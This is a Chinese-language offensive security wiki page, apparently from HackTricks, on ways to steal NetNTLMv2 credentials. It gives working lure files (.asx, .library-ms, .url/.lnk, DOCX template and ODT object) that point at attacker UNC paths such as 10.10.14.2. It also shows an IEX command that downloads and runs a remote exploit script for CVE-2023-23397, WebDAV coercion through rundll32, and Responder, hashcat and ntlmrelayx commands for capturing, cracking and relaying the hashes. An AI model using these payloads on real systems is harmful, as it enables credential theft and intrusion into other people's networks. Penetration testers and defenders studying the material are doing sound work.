# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>窃取 NTLM 凭据的途径

{{#include ../../banners/hacktricks-training.md}}

**查看所有精彩思路：从在线下载 Microsoft Word 文件到 NTLM 泄漏源：[https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/)https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md 和 [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>可写 SMB 共享 + 由资源管理器触发的 UNC 诱饵（ntlm_theft/SCF/LNK/library-ms/desktop.ini）

如果你可以**写入用户或计划任务会在资源管理器中浏览的共享**，就放入元数据指向你的 UNC 的文件（例如 `\\ATTACKER\share`）。浏览该文件夹会触发**隐式 SMB 身份验证**，并向你的监听器泄露 **NetNTLMv2**。<sup>[[1]](#references)</sup>

1. **生成诱饵**（涵盖 SCF/URL/LNK/library-ms/desktop.ini/Office/RTF 等）

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **将它们放到可写共享中**（受害者会打开的任意文件夹）：

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **监听并破解**：

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

Windows 可能会同时访问多个文件；资源管理器预览的任何内容（`BROWSE TO FOLDER`）都无需点击。

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Windows Media Player 播放列表（.ASX/.WAX）

如果能让目标打开或预览你控制的 Windows Media Player 播放列表，就可以将条目指向 UNC 路径来泄露 Net‑NTLMv2。WMP 会尝试通过 SMB 获取所引用的媒体，并进行隐式身份验证。<sup>[[3]](#references)[[4]](#references)</sup>

示例载荷：

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

收集与破解流程：

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>ZIP 内嵌 .library-ms NTLM 泄漏（CVE-2025-24071/24055）

Windows 资源管理器在直接从 ZIP 存档中打开 .library-ms 文件时，会以不安全的方式处理这些文件。如果库定义指向远程 UNC 路径（例如，\\attacker\share），只需浏览或启动 ZIP 中的 .library-ms 文件，资源管理器就会枚举该 UNC 路径，并向攻击者发起 NTLM 身份验证。这会产生 NetNTLMv2，可在离线状态下破解，也可能被中继。<sup>[[2]](#references)</sup>

指向攻击者 UNC 的最简 .library-ms 文件

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

操作步骤
- 使用上述 XML 创建 .library-ms 文件（设置你的 IP/主机名）。
- 将其压缩（在 Windows 上：发送到 → 压缩(zipped)文件夹），然后将 ZIP 文件发送给目标。
- 运行 NTLM 捕获监听器，等待受害者从 ZIP 中打开 .library-ms 文件。


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Outlook 日历提醒声音路径（CVE-2023-23397）– 零点击 Net‑NTLMv2 泄漏

Windows 版 Microsoft Outlook 会处理日历项目中的扩展 MAPI 属性 PidLidReminderFileParameter。如果该属性指向 UNC 路径（例如，\\attacker\share\alert.wav），提醒触发时 Outlook 就会连接 SMB 共享，无需任何点击即可泄露用户的 Net‑NTLMv2。此问题已于 2023 年 3 月 14 日修复，但对于仍在使用旧版系统或尚未修补的设备群，以及历史事件响应而言，这仍然非常相关。<sup>[[5]](#references)</sup>

使用 PowerShell 快速利用（Outlook COM）：

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

监听端：

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

备注
- 只需在提醒触发时受害者的 Windows 版 Outlook 正在运行即可。
- 泄露的信息会产生 Net‑NTLMv2，可用于离线破解或中继（不能用于哈希传递）。


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>.LNK/.URL 图标型零点击 NTLM 泄露（CVE‑2025‑50154 – 绕过 CVE‑2025‑24054）

Windows 资源管理器会自动呈现快捷方式图标。近期研究表明，即使在微软于 2025 年 4 月针对 UNC 图标快捷方式发布补丁后， 仍然可以在无需点击的情况下触发 NTLM 身份验证：将快捷方式目标托管在 UNC 路径上，同时将图标保存在本地（该补丁绕过漏洞被分配编号 CVE‑2025‑50154）。只需查看文件夹，资源管理器就会从远程目标获取元数据，并向攻击者的 SMB 服务器发送 NTLM。<sup>[[6]](#references)</sup>

最简 Internet 快捷方式载荷（.url）：

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

通过 PowerShell 创建程序快捷方式载荷（.lnk）：

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

投递方式
- 将快捷方式放入 ZIP 文件，并诱使受害者浏览其中内容。
- 将快捷方式放到受害者会打开的可写共享位置。
- 在同一文件夹中放入其他诱饵文件，以便资源管理器预览这些项目。

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>通过 ExtraData 图标路径实现零点击 .LNK NTLM 泄露（CVE‑2026‑25185）

Windows 会在**查看/预览**（呈现图标）期间加载 `.lnk` 元数据，而不仅仅是在执行时加载。CVE‑2026‑25185 展示了一条解析路径：**ExtraData** 块会导致 shell 解析图标路径并在**加载期间**访问文件系统；如果路径指向远程位置，就会发送出站 NTLM。

关键触发条件（在 `CShellLink::_LoadFromStream` 中观察到）：
- 在 ExtraData 中包含 **DARWIN_PROPS**（`0xa0000006`）（这是进入图标更新例程的门槛）。
- 包含 **ICON_ENVIRONMENT_PROPS**（`0xa0000007`），并填充 **TargetUnicode**。
- 加载程序会展开 `TargetUnicode` 中的环境变量，并对生成的路径调用 `PathFileExistsW`。

如果 `TargetUnicode` 解析为 UNC 路径（例如 `\\attacker\share\icon.ico`），**只需查看包含该快捷方式的文件夹**就会触发出站身份验证。同一加载路径也可能由**索引**和**防病毒扫描**触发，因此这构成了一个实用的零点击泄露攻击面。<sup>[[7]](#references)</sup>

可在 **LnkMeMaybe** 项目中使用研究工具（解析器/生成器/UI），无需使用 Windows 图形界面即可构建/检查这些结构。<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>通过 `davclnt.dll,DavSetCookie` 强制进行 WebDAV 身份验证 / 验证凭据

可滥用原生 **WebDAV 客户端**，强制当前登录会话向任意 **HTTP/WebDAV** 端点进行身份验证：

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

此方法的用途：
- 对于**攻击者控制的 WebDAV 服务器**，无需部署自定义客户端即可触发 **通过 HTTP 进行 NTLM 身份验证**。
- 对于**内部主机**，这是一种隐蔽的方式，可在横向移动前**验证被盗凭据在哪些地方可用**。<sup>[[9]](#references)</sup>
- 当**出站 SMB 流量受到过滤**，但仍可访问 **HTTP/WebDAV** 时，此命令是不错的替代方案。

操作说明：
- 源主机上必须运行 **WebClient** 服务。
- `rundll32.exe` 会加载 `davclnt.dll`，并让 Windows 使用**当前用户的凭据**处理 WebDAV 身份验证。<sup>[[10]](#references)</sup>
- 如果将其指向你控制的基础设施，请使用支持 NTLM 的 HTTP 监听器/中继，例如：

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

从检测角度来看，针对许多内部系统反复执行 `rundll32.exe davclnt.dll,DavSetCookie`，强烈表明这是在进行**凭据验证 / 类似喷洒攻击的横向移动准备**，而非正常用户行为。<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>用于 WebDAV NTLM 强制认证的远程通知 URI

如果应用会访问远程配置的弹窗或 Web 视图地址，`file://` 地址便可在**无需打开文档或执行有效载荷**的情况下强制发起出站身份验证。在 AOMEI 案例中，一个单像素通知指向远程 `DavWWWRoot` WebDAV 路径。Windows 尝试对此地址进行集成身份验证，从而暴露 NetNTLMv2 挑战-响应信息。触发因素是 URI 访问，而不是弹窗是否可见；此方法仍取决于应用的 URI 处理程序、[Windows WebClient 行为](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution)、以及出站身份验证策略。<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

与上文基于命令的强制认证不同，此入口要求能够控制[软件通知配置](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger)。单像素窗口和高优先级表明，即使通知并不起眼，客户端仍会访问该 URI。<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>通过 Office 远程模板注入（.docx/.dotm）强制 NTLM 身份验证

Office 文档可以引用外部模板。如果将附加模板设为 UNC 路径，打开文档时就会通过 SMB 进行身份验证。

最小化 DOCX 关系文件修改（位于 word/ 内）：

1) 编辑 word/settings.xml，并添加附加模板引用：

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) 编辑 word/_rels/settings.xml.rels，并将 rId1337 指向你的 UNC 路径：

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) 重新打包为 .docx 并提交。运行 SMB 捕获监听器，等待文件被打开。

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>用于 SMB 身份验证的 ODT 外部对象

当文档上传路径接受 `.odt`，但目标不会打开 Office `.docx` 文件时，可改用 OpenDocument 外部对象，而不是 Office 模板。Metasploit 的 `auxiliary/fileformat/odt_badodt` 会生成一个 ODT，其 `content.xml` 中包含类似下方的加载时 `draw:object` 引用。将 `LHOST` 设置为 SMB 监听器的地址，通过允许的工作流上传 ODT，并在用户或文档处理器打开文件时捕获发出的 NetNTLMv2 响应。文件扩展名检查不会检查此嵌入式 URL；目标上的入站 NTLM 限制未必能阻止出站身份验证。<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

有关捕获后的中继或滥用 NTLM 的思路，请参阅：

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>参考资料
- [1] [HTB：Breach – 可写共享诱饵 + Responder 捕获 → 破解 NetNTLMv2 → Kerberoast svc_mssql](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – ZIP .library‑ms 身份验证泄露 (CVE‑2025‑24071/24055) → GenericWrite → AD CS ESC16 提权至 DA (0xdf)](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB：Media — WMP NTLM 泄露 → NTFS 联接点指向 webroot，实现 RCE → FullPowers + GodPotato 提权至 SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5 个 NTLM 漏洞：Microsoft 中未修补的权限提升威胁](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – Microsoft 缓解 Outlook EoP 漏洞 (CVE‑2023‑23397)，并解释通过 PidLidReminderFileParameter 导致的 NTLM 泄露](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – 零点击，一个 NTLM：绕过 Microsoft 安全补丁 (CVE‑2025‑50154)](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe：CVE‑2026‑25185 分析](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [TrustedSec LnkMeMaybe 工具](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – IT 支持来电时：剖析从 Teams 到域被攻陷的 ModeloRAT 活动](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – davclnt.h 标头](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Windows Rundll32 WebDAV 请求](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com - 窃取 NetNTLM 哈希的关注点](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB：Hercules — ODT 外部对象 NTLM 捕获](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google 威胁情报小组和 Mandiant – 调查短暂的供应链篡改事件](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
